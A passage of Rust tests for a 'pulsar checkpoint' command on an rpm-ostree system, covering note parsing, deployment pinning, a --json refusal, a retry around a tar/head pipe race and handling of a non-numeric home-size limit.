        assert_eq!((r.status, r.err.as_str(), r.out.as_str()), (1, *err, ""), "{args:?}");
    }
    assert!(!t.p("checkpoints").exists());
    // `create` and a bare note are the same thing
    let r = t.cp(&["create", "the note"]);
    ok(&r);
    assert!(t.meta(&t.latest()).contains("\"note\": \"the note\""));
    // no rpm-ostree: no deployment to pin or to say anything about
    fs::remove_file(t.p("stub/rpm-ostree")).unwrap();
    let r = t.cp(&[]);
    ok(&r);
    assert!(!r.out.contains("deployment"), "{}", r.out);
    assert!(t.meta(&t.latest()).contains("\"checksum\": \"\""));
}

// ---------------------------------------------------------------------------
// the bash's own reading of its words and numbers (checked against bash)
// ---------------------------------------------------------------------------

#[test]
fn checkpoint_an_empty_first_word_is_create_and_the_word_after_it_the_note() {
    let Some(t) = T::new() else { return };
    // ${1:-create}: '' is create, shifted off; "extra" is the note, and the
    // deployment is pinned as for any checkpoint
    let r = t.cp(&["", "extra"]);
    ok(&r);
    assert!(t.meta(&t.latest()).contains("\"note\": \"extra\""), "{}", t.meta(&t.latest()));
    assert!(t.ostree_log().lines().any(|l| l == "ostree admin pin 1"), "{}", t.ostree_log());
    let r = t.cp(&["--no-home", "", "note2"]);
    ok(&r);
    assert!(t.meta(&t.latest()).contains("\"note\": \"note2\""));
    // and --json is refused as create's
    let r = t.cp(&["", "--json"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: 'checkpoint create' has no --json output\n"));
}

/// `tar ... | head -c N` races, in bash as in the front: when head has its N
/// bytes and exits before tar has written the rest, tar dies of SIGPIPE and
/// the home is "skipped: ... (tar exit 141)"; when tar's output is already in
/// the pipe, nothing is lost and the N bytes are kept. Under load the image
/// build's cargo test hit the first. Run again past that one outcome (and
/// nothing else) until the run the test is about happens.
fn cp_past_the_pipe_race(t: &T) -> R {
    for _ in 0..20 {
        let r = t.cp(&[]);
        if !r.out.contains("(tar exit 141)") {
            return r;
        }
    }
    panic!("tar was cut off by head 20 times in a row");
}

#[test]
fn checkpoint_a_home_max_that_is_no_number_is_said_and_the_default_limit_holds() {
    let Some(mut t) = T::new() else { return };
    t.home();
    t.set("PULSAR_CHECKPOINT_HOME_MAX", "0x10");
    let r = cp_past_the_pipe_race(&t);
    ok(&r);
    assert_eq!(r.err, "pulsar: 0x10: not a number\n");
    let id = t.latest();
    assert!(fs::metadata(t.p(&format!("checkpoints/{id}/home.tar"))).map(|m| m.len()).unwrap_or(0) > 17, "the whole archive");
    assert!(t.p(&format!("checkpoints/{id}/home.manifest")).exists());
    assert!(r.out.contains(" paths saved from "), "{}", r.out);
}
